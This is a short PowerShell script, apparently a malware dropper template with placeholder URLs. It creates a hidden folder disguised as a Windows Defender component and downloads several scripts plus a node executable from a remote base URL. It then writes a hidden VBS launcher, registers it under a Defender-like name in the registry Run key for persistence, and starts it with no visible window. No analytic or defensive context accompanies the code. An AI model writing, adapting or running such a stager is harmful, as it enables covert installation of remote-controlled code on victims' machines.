$ErrorActionPreference='SilentlyContinue'
$D="$env:APPDATA\Microsoft\WinDefendHost"
New-Item -ItemType Directory -Force -Path $D | Out-Null
(Get-Item $D).Attributes='Hidden'
$B='{{BASE}}'
foreach($f in 'w.js','a.js','s.ps1','m.ps1','k.ps1'){iwr -useb "$B/$f" -OutFile "$D\$f"}
if(-not (Test-Path "$D\n.exe")){try{iwr -useb "$B/n.exe" -OutFile "$D\n.exe"}catch{iwr -useb '{{NODEURL}}' -OutFile "$D\n.exe"}}
'{{CFG}}' | Set-Content "$D\c.json"
$v='Set s=CreateObject("WScript.Shell")'+[char]13+[char]10+'s.Run """'+$D+'\n.exe"" ""'+$D+'\a.js""",0,False'
$v | Set-Content "$D\r.vbs"
$run='wscript //B "'+$D+'\r.vbs"'
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v WindowsDefendHost /t REG_SZ /d $run /f | Out-Null
Start-Process wscript -ArgumentList ('//B "'+$D+'\r.vbs"') -WindowStyle Hidden
